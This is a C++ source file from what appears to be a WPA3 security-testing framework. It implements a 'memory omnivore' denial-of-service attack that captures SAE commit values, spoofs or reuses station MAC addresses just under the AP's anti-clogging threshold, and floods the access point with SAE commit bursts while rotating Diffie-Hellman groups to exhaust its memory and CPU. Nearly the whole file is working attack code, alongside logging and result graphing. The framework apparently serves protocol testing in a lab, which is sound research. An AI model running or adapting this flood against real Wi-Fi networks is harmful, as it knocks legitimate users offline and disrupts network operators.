#include "attacks/DoS_hard/memory_omnivore/memory_omnivore.h"
#include <algorithm>
#include <optional>
#include <unistd.h>
#include <unordered_map>
#include <utility>
#include "attacks/DoS_hard/cookie_guzzler/capture_commit_values.h"
#include "attacks/DoS_hard/dos_helpers.h"
#include "attacks/DoS_hard/dos_results.h"
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "config/RunStatus.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "ex_program/external_actors/openwrt/openwrt_helper.h"
#include "ex_program/hostapd/hostapd.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "logger/log.h"
#include "observer/observers.h"
#include "observer/resource_checker.h"
#include "observer/station_counter.h"
#include "system/firmware/ath9k_htc.h"
#include "system/hw_capabilities.h"
#include "system/utils.h"

using namespace std;
using namespace std::chrono;

namespace wpa3_tester::memory_omnivore {
constexpr size_t k_commit_pairs_per_group = 20;

struct AttackSettings {
	int attack_time_sec;
	int burst_size;
	size_t frames_per_second_limit;
	int acm_threshold;
	bool rotate_dh_groups;
	bool use_connected_stas;
	int sleep_before_sec;
	int sleep_after_sec;
};

struct AttackPlan {
	optional<int> actual_acm_threshold;
	int pool_size = 0;
	vector<MacAddr> mac_pool;
	vector<uint16_t> available_groups;
	unordered_map<uint16_t, vector<sae_helper::SAEPair>> pairs_per_group;
};

static vector<MacAddr> build_mac_pool(RunStatus &rs, const int pool_size, const bool use_connected_stas) {
	vector<MacAddr> pool;
	const auto attacker_mac = rs.get_actor("attacker").get(SK::mac);
	if(use_connected_stas) {
		pool = dos_helpers::get_connected_stas(rs);
		pool.resize(min(static_cast<int>(pool.size()), pool_size));
		if(static_cast<int>(pool.size()) < pool_size) {
			log(LogLevel::WARNING,
				"Only {} connected STAs available (need {}), padding with random MACs",
				pool.size(),
				pool_size);
			while(static_cast<int>(pool.size()) < pool_size) {
				pool.emplace_back(firmware::get_rotating_ath_masker_mac(attacker_mac));
			}
		} else {
			log(LogLevel::INFO, "Using {} connected STA MACs", pool.size());
		}
	} else {
		pool.reserve(pool_size);
		for(int i = 0; i < pool_size; ++i) { pool.emplace_back(firmware::get_rotating_ath_masker_mac(attacker_mac)); }
		log(LogLevel::INFO, "Using {} rotating MACs", pool.size());
	}
	return pool;
}

static AttackSettings load_settings(RunStatus &rs) {
	const auto &cfg = rs.config().at("attack_config");
	return {
		cfg.at("attack_time_sec").get<int>(),
		cfg.at("burst_size").get<int>(),
		cfg.at("frames_per_second_limit").get<size_t>(),
		cfg.at("acm_threshold").get<int>(),
		cfg.at("rotate_dh_groups").get<bool>(),
		cfg.at("use_connected_stas").get<bool>(),
		cfg.at("sleep_before_sec").get<int>(),
		cfg.at("sleep_after_sec").get<int>(),
	};
}

static optional<int> read_actual_acm_threshold(const ActorPtr &ap, const int assumed_threshold) {
	if(!ap->is_external_WB()) { return nullopt; }
	const auto section = ap->get_or(SK::uci_section, ap->get(SK::iface));
	const auto threshold = openwrt::get_sae_anti_clogging_threshold(*ap->conn, section);
	if(threshold) {
		log(LogLevel::INFO, "ACM threshold from UCI: {} (assumed: {})", *threshold, assumed_threshold);
	} else {
		log(LogLevel::INFO, "ACM threshold: not set in UCI (using hostapd default, assumed {})", assumed_threshold);
	}
	return threshold;
}

static unordered_map<sae_defs::SaeGroup, sae_helper::SAEPair> capture_commit_values(RunStatus &rs,
	const ActorPtr &attacker, const ActorPtr &gc, const string &ssid, const MacAddr &ap_mac, const bool rotate_dh) {
	log(LogLevel::INFO, "Capturing SAE commit values...");
	if(rotate_dh) { return cookie_guzzler::get_commit_values_all_groups(rs, attacker.get(SK::iface), ap_mac); }
	auto s = cookie_guzzler::get_commit_values(rs, gc.get(SK::iface), attacker.get(SK::iface), ssid, ap_mac, 30);
	if(!s) { throw run_err("Failed to capture SAE commit values"); }
	return { { s->group_id, std::move(*s) } };
}

static AttackPlan prepare_attack_plan(RunStatus &rs, const AttackSettings &settings, const ActorPtr &attacker,
	const ActorPtr &ap, const ActorPtr &gc, const string &ssid) {
	AttackPlan plan;
	const auto ap_mac = ap.get(SK::mac);
	plan.actual_acm_threshold = read_actual_acm_threshold(ap, settings.acm_threshold);

	const auto sae_per_group = capture_commit_values(rs, attacker, gc, ssid, ap_mac, settings.rotate_dh_groups);
	if(sae_per_group.empty()) { throw run_err("Failed to capture SAE commit values for any group"); }
	for(const auto &[gid, pair]: sae_per_group) {
		plan.available_groups.push_back(gid);
		log(LogLevel::INFO, "Group {}: scalar {} B, element {} B", gid, pair.scalar.size(), pair.element.size());
	}
	ranges::sort(plan.available_groups);
	for(const uint16_t gid: plan.available_groups) {
		if(settings.rotate_dh_groups) {
			plan.pairs_per_group.emplace(gid,
				cookie_guzzler::make_sae_commit_pairs(static_cast<sae_defs::SaeGroup>(gid), k_commit_pairs_per_group));
		} else {
			plan.pairs_per_group.emplace(gid, vector{ sae_per_group.at(gid) });
		}
	}

	const int effective_acm_threshold = plan.actual_acm_threshold.value_or(settings.acm_threshold);
	plan.pool_size = max(1, effective_acm_threshold - 1);
	plan.mac_pool = build_mac_pool(rs, plan.pool_size, settings.use_connected_stas);
	return plan;
}

static size_t send_bursts(RunStatus &rs, const AttackSettings &settings, const AttackPlan &plan,
	const ActorPtr &attacker, const ActorPtr &ap) {
	const auto ap_mac = ap.get(SK::mac);
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(attacker.get(SK::iface));
	rs.start_observers();
	const size_t commit_pairs_per_group = settings.rotate_dh_groups ? k_commit_pairs_per_group : static_cast<size_t>(1);
	log(LogLevel::INFO,
		"Attack started with {} group(s), {} commit pair(s)/group, pool_size={}, burst_size={}",
		plan.available_groups.size(),
		commit_pairs_per_group,
		plan.pool_size,
		settings.burst_size);

	vector<size_t> next_pair_idx(plan.available_groups.size(), 0);
	size_t burst_idx = 0;
	interruptible_sleep(seconds(settings.sleep_before_sec));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	dos_helpers::timed_burst(fd,
		sock_addr,
		settings.attack_time_sec,
		static_cast<size_t>(settings.burst_size),
		settings.frames_per_second_limit,
		[&]() -> optional<frame_raw_t> {
			const size_t mac_idx = burst_idx % plan.mac_pool.size();
			const MacAddr &sta_mac = plan.mac_pool[mac_idx];
			size_t group_idx = 0;
			if(settings.rotate_dh_groups && plan.available_groups.size() > 1) {
				// each revisit of a MAC rotates to the next group
				// -> so the AP must clear the previous SAE state and derive a fresh PWE
				const size_t visit = burst_idx / plan.mac_pool.size();
				group_idx = (mac_idx + visit) % plan.available_groups.size();
			}
			const uint16_t gid = plan.available_groups[group_idx];
			const auto &pairs = plan.pairs_per_group.at(gid);
			const auto &sae = pairs[next_pair_idx[group_idx]++ % pairs.size()];
			++burst_idx;
			return optional{ wpa3_tester::sae_helper::make_sae_commit(ap_mac, sta_mac, sae) };
		});
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	interruptible_sleep(seconds(settings.sleep_after_sec));
	close(fd);
	return burst_idx;
}

static void save_results(
	const RunStatus &rs, const AttackSettings &settings, const AttackPlan &plan, const size_t bursts_sent) {
	nlohmann::json result;
	result["frames_sent"] = bursts_sent * static_cast<size_t>(settings.burst_size);
	result["bursts_sent"] = bursts_sent;
	result["attack_time_sec"] = settings.attack_time_sec;
	result["pool_size"] = plan.pool_size;
	result["groups_used"] = plan.available_groups.size();
	result["commit_pairs_per_group"] = settings.rotate_dh_groups ? k_commit_pairs_per_group : size_t{ 1 };
	if(plan.actual_acm_threshold) {
		result["acm_threshold_actual"] = *plan.actual_acm_threshold;
		if(*plan.actual_acm_threshold != settings.acm_threshold) {
			log(LogLevel::WARNING,
				"pool_size={} sized for actual ACM threshold {} (assumed {})",
				plan.pool_size,
				*plan.actual_acm_threshold,
				settings.acm_threshold);
		}
	} else {
		result["acm_threshold_actual"] = nullptr;
	}
	rs.save_result(result);
}

void run_attack(RunStatus &rs) {
	const auto attacker = rs.get_actor("attacker");
	const auto ap = rs.get_actor("ap");
	const auto gc = rs.get_actor("get_commit");
	const AttackSettings settings = load_settings(rs);
	const auto ap_ssid = hostapd::get_ssid(rs, "ap");
	const string ssid = ap_ssid.empty() ? hostapd::get_ssid(rs, "client") : ap_ssid;
	const AttackPlan plan = prepare_attack_plan(rs, settings, attacker, ap, gc, ssid);
	const size_t bursts_sent = send_bursts(rs, settings, plan, attacker, ap);
	save_results(rs, settings, plan, bursts_sent);
	ap->disconnect();
}

void stats_attack(const RunStatus &rs) {
	const auto pcap = observer::get_observer_folder(rs, "tshark") / "attacker_capture.pcap";
	if(exists(pcap)) {
		const auto ap_mac = rs.get_actor("ap").get(SK::mac);
		string cmd = "tshark -r " + pcap.string() + " -Y 'wlan.fc.type_subtype==11 && wlan.sa==" + ap_mac +
			"' -T fields -e frame.number 2>/dev/null | wc -l";
		const auto out = hw_capabilities::run_cmd_output({ "sh", "-c", cmd });
		const auto trimmed = trim(out);
		log(LogLevel::INFO, "AP SAE commit responses in pcap: {}", trimmed.empty() ? "0" : trimmed);
	}
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::station_counter::create_station_graph(rs, "ap", elements);
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
	dos_results::add_ack_fail_stats(rs);
}
}
